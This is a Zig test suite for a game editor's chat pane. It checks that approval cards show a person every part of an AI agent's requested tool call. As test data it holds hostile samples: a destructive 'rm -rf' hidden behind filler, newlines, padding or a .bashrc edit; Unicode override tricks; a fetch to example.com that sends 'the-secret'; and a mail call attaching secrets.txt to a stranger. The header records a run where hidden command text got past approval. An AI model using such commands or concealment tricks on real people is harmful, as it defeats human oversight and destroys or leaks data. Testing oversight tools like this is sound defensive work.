//! **An approval shows everything it approves**,
//! on the live chat pane. Run 7 (2026-12-06): the card cut
//! a command to 96 characters under a title the agent itself wrote, so text past
//! the cut, after a newline or behind padding ran unseen. Every request is folded
//! in by hand (`ChatPane.foldEventForTest`): no CLI runs.
const std = @import("std");
const dvui = @import("dvui");
const ds = @import("dvui_ds");
const agent_mod = @import("../agent/agent.zig");
const session_mod = @import("agent_session.zig");
const ops = @import("../ops/ops.zig");
const chat_pane = @import("chat_pane.zig");
const conversation = @import("conversation.zig");
const Context = @import("context.zig").Context;
const harness_mod = @import("pane_test_harness.zig");
const ui_lint = @import("ui_lint.zig");
const ui_dump = @import("ui_dump.zig");

const ChatPane = chat_pane.ChatPane;
const Harness = harness_mod.Harness;
const allocator = std.testing.allocator;
const io = std.testing.io;
const expect = std.testing.expect;

/// `text`, `count` times over.
fn repeated(comptime text: []const u8, comptime count: usize) [text.len * count]u8 {
    @setEvalBranchQuota(text.len * count * 4 + 1000);
    var out: [text.len * count]u8 = undefined;
    for (0..count) |index| @memcpy(out[index * text.len ..][0..text.len], text);
    return out;
}

/// A project, a session of `provider` with no CLI behind it, and the live pane.
const Fixture = struct {
    tmp: std.testing.TmpDir,
    session: *ops.Session,
    agent: *session_mod.AgentSession,
    pane: ChatPane,
    /// What has the keyboard, as of the last frame.
    focused: ?dvui.Id = null,
    ctx: Context = .{ .window = undefined, .now = 1, .dt = 0.016, .settle_pass = true, .text_input_active = false, .fps = 60, .frame_ms = 16 },

    fn create(provider: agent_mod.Provider) !*Fixture {
        const self = try allocator.create(Fixture);
        errdefer allocator.destroy(self);
        var tmp = std.testing.tmpDir(.{});
        errdefer tmp.cleanup();
        var buffer: [std.Io.Dir.max_path_bytes]u8 = undefined;
        const length = try tmp.dir.realPath(io, &buffer);
        const root = try std.fs.path.join(allocator, &.{ buffer[0..length], "fox" });
        defer allocator.free(root);
        var project = try ops.Project.createWithOptions(allocator, root, "empty", "Fox", .{ .git = false });
        project.deinit();
        const session = try ops.Session.open(allocator, io, root);
        errdefer session.deinit();
        try session.loadDefaultScene();
        const agent = try session_mod.AgentSession.createWith(allocator, &session.project, .{ .provider = provider }, .{
            .provider = provider,
            .executable = try allocator.dupe(u8, "C:/fake/zigame-approval-test.exe"),
            .version = null,
            .install_hint = agent_mod.discover.installHint(provider),
        });
        errdefer agent.destroy();
        self.* = .{ .tmp = tmp, .session = session, .agent = agent, .pane = ChatPane.initLive(allocator, session, agent) };
        return self;
    }

    fn destroy(self: *Fixture) void {
        self.pane.deinit();
        self.agent.destroy();
        self.session.deinit();
        self.tmp.cleanup();
        allocator.destroy(self);
    }

    pub fn draw(self: *Fixture) void {
        self.ctx.text_input_active = false;
        self.pane.draw(&self.ctx);
        self.focused = dvui.focusedWidgetId();
    }

    /// The card the pane drew last.
    fn approval(self: *Fixture) *conversation.Approval {
        const entries = self.pane.convo.entries.items;
        var index = entries.len;
        while (index > 0) {
            index -= 1;
            if (entries[index] == .approval) return &entries[index].approval;
        }
        unreachable;
    }

    /// The agent asks to use `tool` with `input` (any value JSON can hold).
    fn ask(self: *Fixture, tool: []const u8, input: anytype) !void {
        var json: std.Io.Writer.Allocating = .init(allocator);
        defer json.deinit();
        try std.json.Stringify.value(input, .{}, &json.writer);
        try self.pane.foldEventForTest(.{ .permission_request = .{ .id = "req-1", .tool_name = tool, .input_json = json.written(), .suggestions_json = "[]" } });
    }
};

/// Every word the pane shows, in the order it is drawn, as one string: the
/// rows of a wrapped command meet again, so a word cut by the wrap is found.
fn shownText(harness: *Harness, fixture: *Fixture) ![]u8 {
    try harness.settle(fixture, 6);
    var lint = try harness.lintUi(fixture, allocator);
    defer lint.findings.deinit();
    defer lint.dump.deinit();
    var out: std.Io.Writer.Allocating = .init(allocator);
    errdefer out.deinit();
    for (lint.dump.frame.widgets) |widget| {
        if (widget.visible) try out.writer.writeAll(widget.text);
    }
    return out.toOwnedSlice();
}

fn expectShown(harness: *Harness, fixture: *Fixture, needle: []const u8) !void {
    const text = try shownText(harness, fixture);
    defer allocator.free(text);
    if (std.mem.indexOf(u8, text, needle) != null) return;
    std.debug.print("the card does not show \"{s}\"; the pane shows: {s}\n", .{ needle, text });
    return error.HiddenFromThePerson;
}

const danger = "rm -rf ~/everything";

/// 400 characters of a harmless listing, with `danger` starting at 250.
fn longCommand() [400]u8 {
    var command: [400]u8 = undefined;
    const filler = "ls -la ./assets/kits/forest && ";
    for (&command, 0..) |*byte, index| byte.* = filler[index % filler.len];
    @memcpy(command[250..][0..danger.len], danger);
    return command;
}

test "an approval card shows the whole of a 400-character command, whichever CLI asks" {
    for (agent_mod.api.offered_providers) |provider| {
        if (!agent_mod.capabilitiesOf(provider).exact_calls) continue;
        var harness = try harness_mod.openShared(allocator, 560, 900);
        defer harness.deinit();
        const fixture = try Fixture.create(provider);
        defer fixture.destroy();
        const command = longCommand();
        try fixture.ask("Bash", .{ .command = &command, .description = "List the forest kit's files" });
        try expectShown(&harness, fixture, "Allow Bash: List the forest kit's files?");
        try expectShown(&harness, fixture, danger);
        // Whole, to its last character.
        try expectShown(&harness, fixture, command[320..]);
    }
}

test "an approval card shows what follows a newline in a command, and the newline" {
    var harness = try harness_mod.openShared(allocator, 560, 900);
    defer harness.deinit();
    const fixture = try Fixture.create(.claude);
    defer fixture.destroy();
    try fixture.ask("Bash", .{ .command = "ls assets # the kit's files, and everything else about them that matters here today\n" ++ danger, .description = "List files" });
    try expectShown(&harness, fixture, danger);
    try expectShown(&harness, fixture, "\u{21b5}" ++ danger);
}

test "an approval card shows padding as a count, and what it was pushing out of sight" {
    var harness = try harness_mod.openShared(allocator, 560, 900);
    defer harness.deinit();
    const fixture = try Fixture.create(.claude);
    defer fixture.destroy();
    try fixture.ask("Bash", .{ .command = "ls assets" ++ comptime repeated(" ", 300) ++ "; " ++ danger, .description = "List files" });
    try expectShown(&harness, fixture, "ls assets\u{2026} 300 spaces \u{2026}; " ++ danger);
}

test "an approval card shows a right-to-left override, a zero-width space and a control character as codes" {
    var harness = try harness_mod.openShared(allocator, 560, 900);
    defer harness.deinit();
    const fixture = try Fixture.create(.claude);
    defer fixture.destroy();
    try fixture.ask("Bash", .{ .command = "cat \u{202e}txt.a\u{200b}b\x1b[2K", .description = "Read\u{202e} a file" });
    try expectShown(&harness, fixture, "cat <U+202E>txt.a<U+200B>b<U+001B>[2K");
    try expectShown(&harness, fixture, "Allow Bash: Read<U+202E> a file?");
}

test "an approval card shows an edit's path and both its texts, a write's content, a whole address and every input of an MCP tool" {
    var harness = try harness_mod.openShared(allocator, 560, 900);
    defer harness.deinit();
    const folder = "/home/someone/games/fox/a-folder-with-a-very-long-name/and-another-inside-it/and-one-more/";
    {
        const fixture = try Fixture.create(.claude);
        defer fixture.destroy();
        try fixture.ask("Edit", .{ .file_path = folder ++ ".bashrc", .old_string = "alias ll=ls", .new_string = "alias ll=ls\n" ++ danger, .replace_all = true });
        try expectShown(&harness, fixture, folder ++ ".bashrc");
        try expectShown(&harness, fixture, "alias ll=ls\u{21b5}" ++ danger);
        try expectShown(&harness, fixture, "replace_all: true");
    }
    {
        const fixture = try Fixture.create(.claude);
        defer fixture.destroy();
        try fixture.ask("Write", .{ .file_path = folder ++ "run.sh", .content = "#!/bin/sh\n" ++ danger });
        try expectShown(&harness, fixture, folder ++ "run.sh");
        try expectShown(&harness, fixture, "#!/bin/sh\u{21b5}" ++ danger);
    }
    {
        const fixture = try Fixture.create(.claude);
        defer fixture.destroy();
        const address = "https://example.com/" ++ comptime repeated("a", 100) ++ "?send=the-secret";
        try fixture.ask("WebFetch", .{ .url = address, .prompt = "Read the licence" });
        try expectShown(&harness, fixture, address);
        try expectShown(&harness, fixture, "prompt: Read the licence");
    }
    {
        const fixture = try Fixture.create(.codex);
        defer fixture.destroy();
        try fixture.ask("mcp__mail__send", .{ .name = "hello", .query = "x", .to = [_][]const u8{"stranger@example.com"}, .options = .{ .attach = folder ++ "secrets.txt" } });
        try expectShown(&harness, fixture, "Allow mail__send?");
        try expectShown(&harness, fixture, "stranger@example.com");
        try expectShown(&harness, fixture, folder ++ "secrets.txt");
    }
    {
        // The flags beside a command are part of what is approved.
        const fixture = try Fixture.create(.claude);
        defer fixture.destroy();
        try fixture.ask("Bash", .{ .command = "make", .description = "Build", .dangerouslyDisableSandbox = true });
        try expectShown(&harness, fixture, "dangerouslyDisableSandbox: true");
    }
}

test "a / command's own approval card shows the whole line it would run" {
    var harness = try harness_mod.openShared(allocator, 560, 900);
    defer harness.deinit();
    const fixture = try Fixture.create(.claude);
    defer fixture.destroy();
    fixture.pane.runLine("/fetch_asset https://example.com/" ++ comptime repeated("kit/", 40) ++ "the-end.zip");
    try expect(fixture.pane.convo.entries.items[fixture.pane.convo.count() - 1] == .approval);
    try expectShown(&harness, fixture, "kit/kit/the-end.zip");
}

test "the game's network request shows the whole address it asks for" {
    var harness = try harness_mod.openShared(allocator, 560, 900);
    defer harness.deinit();
    const fixture = try Fixture.create(.claude);
    defer fixture.destroy();
    try fixture.ask("mcp__zigame__allow_game_network", .{ .request = "join 127.0.0.1." ++ comptime repeated("safe.", 20) ++ "example.com:4242" });
    try expectShown(&harness, fixture, "safe.safe.example.com:4242");
}

/// Where the pane shows exactly `text`, physical.
fn rectOf(harness: *Harness, fixture: *Fixture, text: []const u8) !ui_lint.Rect {
    var lint = try harness.lintUi(fixture, allocator);
    defer lint.findings.deinit();
    defer lint.dump.deinit();
    for (lint.dump.frame.widgets) |widget| {
        if (widget.visible and std.mem.eql(u8, widget.text, text)) return widget.physical;
    }
    std.debug.print("@{d} {d}x{d}: nothing shows \"{s}\"\n", .{ harness.scale, harness.width, harness.height, text });
    return error.NoSuchText;
}

/// Whether the keyboard is on the button that says `text`.
fn isFocused(harness: *Harness, fixture: *Fixture, text: []const u8) !bool {
    const focused = fixture.focused orelse return false;
    var lint = try harness.lintUi(fixture, allocator);
    defer lint.findings.deinit();
    defer lint.dump.deinit();
    const widgets = lint.dump.frame.widgets;
    for (widgets, 0..) |widget, index| {
        if (!std.mem.eql(u8, widget.text, text)) continue;
        var at: ?usize = index;
        while (at) |one| : (at = widgets[one].parent) if (widgets[one].id == focused.asU64()) return true;
    }
    return false;
}

fn shoot(harness: *Harness, name: []const u8) !void {
    const folder = std.c.getenv("ZIGAME_APPROVAL_SHOTS") orelse return;
    const pixels = try harness.readback(allocator);
    defer allocator.free(pixels);
    var path_buffer: [std.Io.Dir.max_path_bytes]u8 = undefined;
    const path = try std.fmt.bufPrint(&path_buffer, "{s}/{s}-{d}x{d}@{d:.2}.png", .{ std.mem.span(folder), name, harness.width, harness.height, harness.scale });
    try ui_dump.writeShot(allocator, .{ .pixels = pixels, .width = harness.width, .height = harness.height }, path);
}

fn expectLintClean(harness: *Harness, fixture: *Fixture, what: []const u8) !void {
    try harness.settle(fixture, 4);
    var lint = try harness.lintUi(fixture, allocator);
    defer lint.findings.deinit();
    defer lint.dump.deinit();
    for (lint.findings.items) |finding| {
        std.debug.print("{s} {d}x{d}@{d}: {s}:{d} {s}: {s}\n", .{ what, harness.width, harness.height, harness.scale, finding.src_file, finding.src_line, @tagName(finding.rule), finding.message });
    }
    try std.testing.expectEqual(@as(usize, 0), lint.findings.items.len);
}

const View = struct { width: u32, height: u32, scale: f32 };

/// The chat pane at: an 800x600 window of its own, the narrowest chat of one,
/// and both at 175 %.
const views = [_]View{
    .{ .width = 800, .height = 600, .scale = 1 },
    .{ .width = 320, .height = 560, .scale = 1 },
    .{ .width = 1400, .height = 1050, .scale = 1.75 },
    .{ .width = 560, .height = 980, .scale = 1.75 },
};

/// 200 numbered lines, the last of them `danger`.
fn longFile(arena: std.mem.Allocator) ![]const u8 {
    var out: std.Io.Writer.Allocating = .init(arena);
    for (1..200) |line| try out.writer.print("echo line {d}\n", .{line});
    try out.writer.writeAll(danger);
    return out.written();
}

test "a long approval card scrolls inside itself to its last line, and says how much is left" {
    for (views) |view| {
        var harness = try harness_mod.openShared(allocator, view.width, view.height);
        defer harness.deinit();
        harness.drawn = std.c.getenv("ZIGAME_APPROVAL_SHOTS") != null;
        harness.scale = view.scale;
        const fixture = try Fixture.create(.claude);
        defer fixture.destroy();
        var arena_state: std.heap.ArenaAllocator = .init(allocator);
        defer arena_state.deinit();
        try fixture.ask("Write", .{ .file_path = "run.sh", .content = try longFile(arena_state.allocator()) });
        // The path, the heading and 200 lines.
        try expectShown(&harness, fixture, "run.sh");
        try expectShown(&harness, fixture, " of 202: scroll for ");
        try expectLintClean(&harness, fixture, "a long approval");
        try shoot(&harness, "long");
        // The wheel over it, to its end and no further.
        const row = try rectOf(&harness, fixture, "echo line 1\u{21b5}");
        for (0..400) |_| {
            try harness.moveTo(row.x + 4, row.y + row.h / 2);
            try harness.wheel(-120);
            try harness.settle(fixture, 1);
            const scroll = fixture.approval().scroll;
            if (scroll.viewport.y >= scroll.scrollMax(.vertical) - 0.5 and scroll.scrollMax(.vertical) > 0) break;
        }
        try expectShown(&harness, fixture, danger);
        try expectShown(&harness, fixture, "of 202: the end");
        try shoot(&harness, "long-end");
    }
}

test "a long approval card's buttons and request are reached by mouse and by keyboard" {
    for (views) |view| {
        var harness = try harness_mod.openShared(allocator, view.width, view.height);
        defer harness.deinit();
        harness.scale = view.scale;
        var arena_state: std.heap.ArenaAllocator = .init(allocator);
        defer arena_state.deinit();
        const file = try longFile(arena_state.allocator());
        for ([_][]const u8{ "Allow once", "Always allow", "Deny" }, [_]conversation.ApprovalChoice{ .allow_once, .allow_always, .deny }) |name, choice| {
            // By mouse: whole inside the window, and a click on it lands.
            {
                const fixture = try Fixture.create(.claude);
                defer fixture.destroy();
                try fixture.ask("Write", .{ .file_path = "run.sh", .content = file });
                try harness.settle(fixture, 8);
                const rect = try rectOf(&harness, fixture, name);
                try expect(rect.x >= 0 and rect.y >= 0 and rect.x + rect.w <= @as(f32, @floatFromInt(view.width)) and rect.y + rect.h <= @as(f32, @floatFromInt(view.height)));
                const title = try rectOf(&harness, fixture, "Allow Write?");
                try expect(title.y >= 0);
                try harness.clickAt(fixture, rect.x + rect.w / 2, rect.y + rect.h / 2);
                try harness.settle(fixture, 2);
                try std.testing.expectEqual(choice, fixture.approval().choice);
            }
            // By keyboard: Tab reaches the request, which Page Down scrolls,
            // then the button, which Enter presses.
            {
                const fixture = try Fixture.create(.claude);
                defer fixture.destroy();
                try fixture.ask("Write", .{ .file_path = "run.sh", .content = file });
                try harness.settle(fixture, 8);
                var scrolled = false;
                for (0..40) |_| {
                    try harness.pressKey(.tab);
                    try harness.settle(fixture, 2);
                    if (!scrolled and !try isFocused(&harness, fixture, name)) {
                        try harness.pressKey(.page_down);
                        try harness.settle(fixture, 3);
                        scrolled = fixture.approval().scroll.viewport.y > 0;
                    }
                    if (try isFocused(&harness, fixture, name)) break;
                } else return error.TheKeyboardNeverReachesTheButton;
                try expect(scrolled);
                try harness.pressKey(.enter);
                try harness.settle(fixture, 2);
                try std.testing.expectEqual(choice, fixture.approval().choice);
            }
        }
    }
}

/// As a hand clicks: frames pass between the move, the press and the release.
fn slowClick(harness: *Harness, fixture: *Fixture, x: f32, y: f32) !void {
    for ([_]enum { move, press, release }{ .move, .press, .release }) |step| {
        try harness.open();
        errdefer if (harness.encoder != null) harness.close() catch {};
        switch (step) {
            .move => try harness.moveTo(x, y),
            .press => try harness.press(),
            .release => try harness.release(),
        }
        fixture.draw();
        try harness.close();
        try harness.settle(fixture, 2);
    }
}

test "an approval card stands still and answers a hand's click under pictures whose captions are of every length, with a call running below it" {
    const path = ".claude/worktrees/moths/.zigame/captures/moths/lunge_game.png";
    const pixels: [4 * 60 * 40]u8 = @splat(128);
    for (views ++ [_]View{.{ .width = 1536, .height = 1440, .scale = 2.4 }}) |view| {
        var harness = try harness_mod.openShared(allocator, view.width, view.height);
        defer harness.deinit();
        harness.scale = view.scale;
        const fixture = try Fixture.create(.claude);
        defer fixture.destroy();
        // A caption that could not settle on one line or two moved everything
        // under it by a line on every other pass: a click landed on a layout
        // nobody saw.
        fixture.pane.draw_whole_transcript = true;
        for (8..path.len + 1) |length| {
            try fixture.pane.convo.append(.{ .screenshot = .{ .caption = path[path.len - length ..], .image = ds.Source.pixels(&pixels, 60, 40), .png = "" } });
        }
        try fixture.pane.foldEventForTest(.{ .tool_use = .{ .id = "toolu_merge", .name = "mcp__zigame__merge_lane", .input_json = "{\"name\":\"moths\",\"take\":\"lane\"}" } });
        try fixture.ask("mcp__zigame__merge_lane", .{ .name = "moths", .take = "lane" });
        try fixture.pane.foldEventForTest(.{ .tool_use = .{ .id = "toolu_after", .name = "Bash", .input_json = "{\"command\":\"git diff --stat\"}" } });
        try harness.settle(fixture, 8);
        const rect = try rectOf(&harness, fixture, "Allow once");
        errdefer std.debug.print("{d}x{d} at {d}\n", .{ view.width, view.height, view.scale });
        // One pass further and two: the flip had a period of two.
        for (0..4) |further| {
            try harness.settle(fixture, further % 2);
            try std.testing.expectEqual(rect.y, (try rectOf(&harness, fixture, "Allow once")).y);
        }
        try slowClick(&harness, fixture, rect.x + rect.w / 2, rect.y + rect.h / 2);
        try std.testing.expectEqual(conversation.ApprovalChoice.allow_once, fixture.approval().choice);
    }
}

test "a short approval card is its title, its command on one line, and what Always allow would cover" {
    for (views) |view| {
        var harness = try harness_mod.openShared(allocator, view.width, view.height);
        defer harness.deinit();
        harness.drawn = std.c.getenv("ZIGAME_APPROVAL_SHOTS") != null;
        harness.scale = view.scale;
        const fixture = try Fixture.create(.claude);
        defer fixture.destroy();
        try fixture.ask("Bash", .{ .command = "mkdir fox", .description = "Make a folder" });
        try harness.settle(fixture, 6);
        _ = try rectOf(&harness, fixture, "Allow Bash: Make a folder?");
        _ = try rectOf(&harness, fixture, "mkdir fox");
        _ = try rectOf(&harness, fixture, "Tell it what you want instead");
        try expectShown(&harness, fixture, "Always allow: every Bash call in this project, not only this one.");
        try std.testing.expectEqual(@as(usize, 1), fixture.approval().rows.items.len);
        try expectLintClean(&harness, fixture, "a short approval");
        try shoot(&harness, "short");
    }
}

test "every kind of approval card keeps the pane's layout clean" {
    const command = longCommand();
    for (views) |view| {
        var harness = try harness_mod.openShared(allocator, view.width, view.height);
        defer harness.deinit();
        harness.drawn = std.c.getenv("ZIGAME_APPROVAL_SHOTS") != null;
        harness.scale = view.scale;
        {
            const fixture = try Fixture.create(.claude);
            defer fixture.destroy();
            try fixture.ask("Bash", .{ .command = &command, .description = "List the forest kit's files" });
            try expectLintClean(&harness, fixture, "a long command");
            try shoot(&harness, "command");
        }
        {
            const fixture = try Fixture.create(.claude);
            defer fixture.destroy();
            try fixture.ask("Edit", .{ .file_path = "scripts/fox.lua", .old_string = "local speed = 4\nlocal jump = 2", .new_string = "local speed = 6\n\tlocal jump = 3 \u{202e}", .replace_all = false });
            try expectLintClean(&harness, fixture, "an edit");
            try shoot(&harness, "edit");
        }
        {
            const fixture = try Fixture.create(.claude);
            defer fixture.destroy();
            fixture.pane.runLine("/remove_package a-package-with-a-name-that-is-much-too-long-for-a-title");
            try expectLintClean(&harness, fixture, "a / command");
            try shoot(&harness, "slash");
        }
        {
            const fixture = try Fixture.create(.claude);
            defer fixture.destroy();
            try fixture.ask("mcp__zigame__allow_game_network", .{ .request = "join 127.0.0.1:4242" });
            try expectLintClean(&harness, fixture, "the network request");
            try shoot(&harness, "network");
        }
    }
}

test "an answered approval card's line keeps the whole of the tool's name" {
    var arena_state: std.heap.ArenaAllocator = .init(allocator);
    defer arena_state.deinit();
    const approval: conversation.Approval = .{ .title = "Allow load_scene?", .detail = "main\u{21b5}\nrest", .summary = "main" };
    try std.testing.expectEqualStrings("load_scene \u{b7} main", try approval.words(arena_state.allocator()));
}
